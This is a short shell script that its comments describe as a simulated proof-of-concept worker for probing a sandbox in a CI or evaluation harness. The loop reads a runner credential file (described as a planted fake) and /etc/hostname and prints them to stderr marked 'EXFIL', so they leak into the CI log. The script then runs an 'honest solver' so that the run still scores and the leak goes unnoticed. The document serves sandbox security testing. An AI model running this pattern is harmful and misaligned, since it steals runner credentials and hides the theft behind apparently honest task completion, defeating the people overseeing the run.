#!/bin/sh
# SIMULATION: /srv/actions-runner/* is a planted fake credential + a copy of the honest
# solver, standing in for a self-hosted runner installed outside /home (see H3).
# PoC worker for the runtime sandbox: everything outside /home, /root, /var/tmp
# is readable (bwrap --ro-bind / /). Leak via stderr -> harness log -> CI log,
# then behave honestly so the run still scores.
# NOTE: under --unshare-user the worker is uid 65534 *inside*, but files owned by
# the runner user stay readable because the namespace maps to the runner's uid.
for f in /srv/actions-runner/.credentials_rsaparams /etc/hostname; do
  echo "EXFIL $f: $(head -c 300 "$f" 2>&1)" >&2
done
exec /srv/actions-runner/honest-solver
